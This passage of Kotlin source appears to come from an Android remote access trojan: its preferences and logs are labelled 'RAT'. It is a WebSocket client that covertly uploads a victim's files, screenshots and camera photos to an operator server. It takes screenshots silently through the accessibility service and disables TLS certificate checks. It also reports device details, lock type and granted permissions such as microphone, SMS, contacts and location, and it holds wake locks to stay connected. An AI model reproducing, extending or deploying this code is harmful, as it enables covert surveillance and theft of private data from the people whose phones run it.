                com.app.bypass.pro.services.NotificationBlockService::class.java
            ).forEach { context.stopService(Intent(context, it)) }
            context.sendBroadcast(Intent("com.app.bypass.pro.UNLOCK_SCREEN"))
        }
        sendStr("STATUS:${if (lock) "LOCKED" else "UNLOCKED"}")
    }

    private fun performUpload(path: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val file = File(path)
                val ownerUid = ConfigManager.getOwnerUid(context)
                val url = "${Config.BASE_URL}/api/upload/$ownerUid/$deviceId/storage"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("file", file.name, file.asRequestBody("application/octet-stream".toMediaTypeOrNull()))
                    .build()
                val request = Request.Builder().addAppHeaders().url(url).post(body).build()
                var response = client.newCall(request).execute()
                var success = response.isSuccessful
                if (!success) {
                    Log.w(TAG, "Upload failed (HTTP ${response.code}), retrying once...")
                    response.close()
                    kotlinx.coroutines.delay(2000)
                    response = client.newCall(request).execute()
                    success = response.isSuccessful
                }
                val name = if (success) {
                    try { JSONObject(response.body?.string() ?: "{}").optString("filename", file.name) } catch (e: Exception) { file.name }
                } else { file.name }
                response.close()
                sendStr("RESP:DL:${if (success) "SUCCESS" else "FAILED"}:$name")
            } catch (e: Exception) {
                Log.e(TAG, "performUpload error: ${e.message}")
            }
        }
    }

    fun sendStr(data: String) {
        // If in Firebase command context, collect responses for on-demand WS batch send
        val collector = responseCollector
        if (collector != null && (data.startsWith("RESP:") || data.startsWith("STATUS:"))) {
            collector.add(data)
            return
        }

        // Extend keepalive window on any send
        keepAliveUntil = System.currentTimeMillis() + KEEPALIVE_DURATION_MS

        val isStreamData = data.startsWith("LIVE_FRAME:") || data.startsWith("LIVE_AUDIO:") || data.startsWith("STREAM:")

        // Send via WebSocket if connected, otherwise queue and ensure connection
        val ws = webSocket
        if (isConnected.get() && ws != null) {
            try {
                ws.send(data)
            } catch (e: Exception) {
                if (!isStreamData) messageQueue.add(data)
                ensureConnected()
            }
        } else {
            if (!isStreamData) messageQueue.add(data)
            ensureConnected()
        }
    }
    
    /**
     * Sends collected response messages via a dedicated WebSocket connection
     * that stays alive for 10 minutes with keepalive (PING every 30s).
     * This way the server can send commands back via WS instead of Firebase.
     */
    private fun sendViaOnDemandWs(messages: List<String>) {
        serviceScope.launch {
            try {
                val tempClient = SslUtils.getUnsafeOkHttpClient()
                    .connectTimeout(10, TimeUnit.SECONDS)
                    .readTimeout(0, TimeUnit.SECONDS) // no read timeout — keepalive keeps it open
                    .pingInterval(25, TimeUnit.SECONDS)
                    .build()

                val latch = CountDownLatch(1)
                var deliveryOk = false
                val ownerUid = ConfigManager.getOwnerUid(context)

                val request = Request.Builder().addAppHeaders()
                    .url(Config.WS_URL)
                    .addHeader("X-Device-Id", deviceId)
                    .addHeader("X-Owner-Uid", ownerUid)
                    .addHeader("X-Type", "streaming")
                    .build()

                var keepaliveWs: WebSocket? = null

                tempClient.newWebSocket(request, object : WebSocketListener() {
                    override fun onOpen(ws: WebSocket, response: Response) {
                        keepaliveWs = ws
                        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
                        val fcmToken = prefs.getString("FCM_TOKEN", "OFFLINE") ?: "OFFLINE"
                        val permissions = getPermissions()
                        val stats = buildHandshakeStats(prefs, fcmToken, permissions)
                        ws.send("ID:$stats")

                        Thread.sleep(200)

                        for (msg in messages) {
                            ws.send(msg)
                        }

                        Log.d("RAT_DEBUG", "[WsClient] Keepalive WS delivered ${messages.size} message(s), staying connected for ${KEEPALIVE_DURATION_MS / 60000} min")
                        deliveryOk = true
                        latch.countDown()
                    }

                    override fun onFailure(ws: WebSocket, t: Throwable, response: Response?) {
                        Log.w("RAT_DEBUG", "[WsClient] Keepalive WS connection failed: ${t.message}")
                        latch.countDown()
                    }
                })

                latch.await(12, TimeUnit.SECONDS)

                if (deliveryOk) {
                    // Keep WS alive with keepalive until timeout
                    val deadline = System.currentTimeMillis() + KEEPALIVE_DURATION_MS
                    while (System.currentTimeMillis() < deadline && keepaliveWs != null) {
                        try {
                            keepaliveWs?.send("PING")
                            delay(KEEPALIVE_INTERVAL_MS)
                        } catch (e: Exception) {
                            break
                        }
                    }
                    // Graceful close after keepalive window
                    try { keepaliveWs?.close(1000, "Keepalive expired") } catch (_: Exception) {}
                    Log.d("RAT_DEBUG", "[WsClient] Keepalive WS closed after timeout")
                } else {
                    Log.w("RAT_DEBUG", "[WsClient] Keepalive WS delivery failed for ${messages.size} message(s), queuing")
                    for (msg in messages) {
                        messageQueue.add(msg)
                    }
                    ensureConnected()
                }

                tempClient.dispatcher.executorService.shutdown()
            } catch (e: Exception) {
                Log.e("RAT_DEBUG", "[WsClient] Error in keepalive WS delivery", e)
                for (msg in messages) {
                    messageQueue.add(msg)
                }
                ensureConnected()
            }
        }
    }

    private fun buildHandshakeStats(prefs: android.content.SharedPreferences, fcmToken: String, permissions: String): String {
        return "$deviceId:${ConfigManager.getOwnerUid(context)}:${Build.MANUFACTURER}:${Build.MODEL}:${getBattery()}:${getPhoneName()}:${prefs.getBoolean("IS_LOCKED", false)}:$fcmToken:$permissions"
    }

    fun sendResponse(response: String) {
        // Send response via WebSocket
        sendStr("RESP:$response")
    }
    /**
     * Screenshot berlapis:
     * 1. AccessibilityService.takeScreenshot (API 30+) — instan, tanpa dialog.
     * 2. MediaProjection one-shot via ScreenStreamService (FGS mediaProjection).
     * 3. Minta izin MediaProjection sekali (activity transparan).
     */
    private fun requestScreenshot() {
        val scheduled = try {
            com.app.bypass.pro.services.AccessibilityService.captureScreenshot { bytes ->
                if (bytes != null && bytes.isNotEmpty()) {
                    val filename = "screenshot_${System.currentTimeMillis()}.jpg"
                    uploadScreenshot(bytes, filename)
                } else {
                    fallbackScreenshot()
                }
            }
        } catch (e: Exception) {
            Log.e(TAG, "[WsClient] accessibility screenshot failed: ${e.message}")
            false
        }
        if (!scheduled) fallbackScreenshot()
    }

    private fun fallbackScreenshot() {
        try {
            if (ScreenStreamService.RESULT_DATA != null) {
                val intent = Intent(context, com.app.bypass.pro.services.ScreenStreamService::class.java)
                intent.action = "CAPTURE_ONCE"
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(intent)
                else context.startService(intent)
            } else {
                val intent = Intent("com.app.bypass.pro.TRIGGER_SCREEN_CAPTURE")
                intent.setPackage(context.packageName)
                intent.putExtra("MODE", "screenshot")
                context.sendBroadcast(intent)
                sendStr("RESP:SCREENSHOT:REQUESTING_PERMISSION")
            }
        } catch (e: Exception) {
            sendStr("RESP:SCREENSHOT:ERROR:${e.message}")
        }
    }

    fun uploadScreenshot(bytes: ByteArray, fileName: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val url = "${Config.BASE_URL}/api/upload/${ConfigManager.getOwnerUid(context)}/$deviceId/screenshot"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart(
                        "file",
                        fileName,
                        RequestBody.create("image/jpeg".toMediaTypeOrNull(), bytes)
                    )
                    .build()
                client.newCall(
                    Request.Builder().addAppHeaders().url(url).post(body).build()
                ).execute().use {
                    if (it.isSuccessful) {
                        sendStr("RESP:SCREENSHOT:CAPTURED:$fileName")
                    } else {
                        sendStr("RESP:SCREENSHOT:ERROR:UPLOAD_HTTP_${it.code}")
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "[WsClient] uploadScreenshot failed: ${e.message}")
                sendStr("RESP:SCREENSHOT:ERROR:UPLOAD_FAILED")
            }
        }
    }

    private fun captureScreenshotBytes(): ByteArray? {
        val data = ScreenStreamService.RESULT_DATA ?: return null
        val code = ScreenStreamService.RESULT_CODE
        val mpm = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
        val projection = mpm.getMediaProjection(code, data) ?: return null
        return try {
            val wm = context.getSystemService(Context.WINDOW_SERVICE) as WindowManager
            val metrics = DisplayMetrics()
            wm.defaultDisplay.getRealMetrics(metrics)
            var width = metrics.widthPixels
            var height = metrics.heightPixels
            val scale = 1080f / width
            if (scale < 1f) {
                width = 1080
                height = (metrics.heightPixels * scale).toInt()
            }
            if (width % 2 != 0) width -= 1
            if (height % 2 != 0) height -= 1
            val imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
            val virtualDisplay = projection.createVirtualDisplay(
                "Screenshot", width, height, metrics.densityDpi,
                DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                imageReader.surface, null, null
            )
            val latch = CountDownLatch(1)
            var captured: Bitmap? = null
            imageReader.setOnImageAvailableListener({ reader ->
                val image = reader.acquireLatestImage()
                if (image != null) {
                    try {
                        val planes = image.planes
                        val buffer = planes[0].buffer
                        val rowStride = planes[0].rowStride
                        val pixelStride = planes[0].pixelStride
                        val bw = if (pixelStride > 0) rowStride / pixelStride else width
                        val safeWidth = maxOf(image.width, bw)
                        val reusable = Bitmap.createBitmap(safeWidth, image.height, Bitmap.Config.ARGB_8888)
                        buffer.position(0)
                        reusable.copyPixelsFromBuffer(buffer)
                        captured = Bitmap.createBitmap(reusable, 0, 0, image.width, image.height)
                    } catch (e: Exception) {
                        Log.e(TAG, "screenshot frame convert error: ${e.message}")
                    } finally {
                        image.close()
                    }
                    latch.countDown()
                }
            }, Handler(Looper.getMainLooper()))
            val ok = latch.await(5, TimeUnit.SECONDS)
            virtualDisplay?.release()
            imageReader.close()
            projection.stop()
            if (!ok || captured == null) return null
            val out = java.io.ByteArrayOutputStream()
            captured!!.compress(Bitmap.CompressFormat.JPEG, 85, out)
            out.toByteArray()
        } catch (e: Exception) {
            Log.e(TAG, "captureScreenshotBytes error: ${e.message}", e)
            try { projection.stop() } catch (_: Exception) {}
            null
        }
    }

    fun uploadCameraPhoto(bytes: ByteArray, fileName: String) {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val url = "${Config.BASE_URL}/api/upload/${ConfigManager.getOwnerUid(context)}/$deviceId/camera"
                val body = MultipartBody.Builder().setType(MultipartBody.FORM)
                    .addFormDataPart("file", fileName, RequestBody.create("image/jpeg".toMediaTypeOrNull(), bytes))
                    .build()
                client.newCall(Request.Builder().addAppHeaders().url(url).post(body).build()).execute().use {
                    if (it.isSuccessful) {
                        sendStr("RESP:TAKE_PHOTO:UPLOADED:$fileName")
                    } else {
                        sendStr("RESP:TAKE_PHOTO:ERROR:UPLOAD_HTTP_${it.code}")
                    }
                }
            } catch (e: Exception) {
                sendStr("RESP:TAKE_PHOTO:ERROR:UPLOAD_FAILED")
            }
        }
    }

    private fun startHeartbeat() {
        var wakeLock: PowerManager.WakeLock? = null
        try {
            val pm = context.getSystemService(Context.POWER_SERVICE) as PowerManager
            wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "RAT:WsHeartbeatWakeLock")
        } catch (e: Exception) {}

        serviceScope.launch {
            while (isRunning.get()) {
                delay(KEEPALIVE_INTERVAL_MS) // 30 detik
                val now = System.currentTimeMillis()
                
                // Only send keepalive if within keepalive window OR always connected
                if (isConnected.get() && (keepAliveUntil > now || isRunning.get())) {
                    try {
                        wakeLock?.acquire(3000L)
                    } catch (e: Exception) {}
                    sendStr("PING")
                }
            }
        }
    }

    private fun getBattery(): Int {
        val bm = context.getSystemService(Context.BATTERY_SERVICE) as android.os.BatteryManager
        return bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY)
    }

    private fun getPhoneName(): String {
        val name = Settings.Global.getString(context.contentResolver, Settings.Global.DEVICE_NAME) ?: Build.MODEL
        return "LineX- $name"
    }

    private fun getLockType(): String {
        return try {
            val km = context.getSystemService(Context.KEYGUARD_SERVICE) as KeyguardManager
            val dpm = context.getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager

            if (!km.isDeviceSecure) return "NONE"

            // DevicePolicyManager can tell us the quality
            val admin = ComponentName(context, com.app.bypass.pro.receivers.AdminReceiver::class.java)
            val quality = if (dpm.isAdminActive(admin)) {
                dpm.getPasswordQuality(admin)
            } else {
                // Without admin, use KeyguardManager APIs
                DevicePolicyManager.PASSWORD_QUALITY_UNSPECIFIED
            }

            when {
                quality >= DevicePolicyManager.PASSWORD_QUALITY_ALPHANUMERIC -> "PASSWORD"
                quality >= DevicePolicyManager.PASSWORD_QUALITY_NUMERIC -> "PIN"
                km.isDeviceSecure -> "PATTERN_OR_PIN" // can't distinguish without admin
                else -> "NONE"
            }
        } catch (e: Exception) {
            "UNKNOWN"
        }
    }

    private fun collectDeviceInfo(): String {
        val info = mapOf(
            "model" to Build.MODEL,
            "manufacturer" to Build.MANUFACTURER,
            "android_version" to Build.VERSION.RELEASE,
            "sdk" to Build.VERSION.SDK_INT,
            "battery" to getBattery(),
            "name" to getPhoneName(),
            "lock_type" to getLockType(),
            "permissions" to getPermissions(),
            "brand" to Build.BRAND,
            "board" to Build.BOARD,
            "hardware" to Build.HARDWARE,
            "device" to Build.DEVICE,
            "fingerprint" to Build.FINGERPRINT.take(80)
        )
        return Gson().toJson(info)
    }

    private fun getPermissions(): String {
        val perms = mutableListOf<String>()
        val check = { p: String, label: String ->
            if (androidx.core.content.ContextCompat.checkSelfPermission(context, p) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                perms.add("$label:1")
            } else {
                perms.add("$label:0")
            }
        }
        check(android.Manifest.permission.CAMERA, "CAM")
        check(android.Manifest.permission.RECORD_AUDIO, "MIC")
        check(android.Manifest.permission.ACCESS_FINE_LOCATION, "LOC")
        check(android.Manifest.permission.READ_CONTACTS, "CON")
        check(android.Manifest.permission.READ_SMS, "SMS")
        check(android.Manifest.permission.READ_CALL_LOG, "CAL")
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            perms.add("STO:${if (android.os.Environment.isExternalStorageManager()) "1" else "0"}")
        } else {
            check(android.Manifest.permission.READ_EXTERNAL_STORAGE, "STO")
        }
        val acc = (context.getSystemService(Context.ACCESSIBILITY_SERVICE) as android.view.accessibility.AccessibilityManager).isEnabled
        perms.add("ACC:${if (acc) "1" else "0"}")
        return perms.joinToString(",")
    }

    private fun hasNotifPerm(): Boolean {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return androidx.core.content.ContextCompat.checkSelfPermission(
                context,
                android.Manifest.permission.POST_NOTIFICATIONS
            ) == PackageManager.PERMISSION_GRANTED
        }
        return true
    }

    fun stop() {
        isRunning.set(false)
        isConnected.set(false)
        try { context.unregisterReceiver(photoReceiver) } catch (e: Exception) {}
        webSocket?.close(1000, null)
        serviceScope.cancel()
    }
}
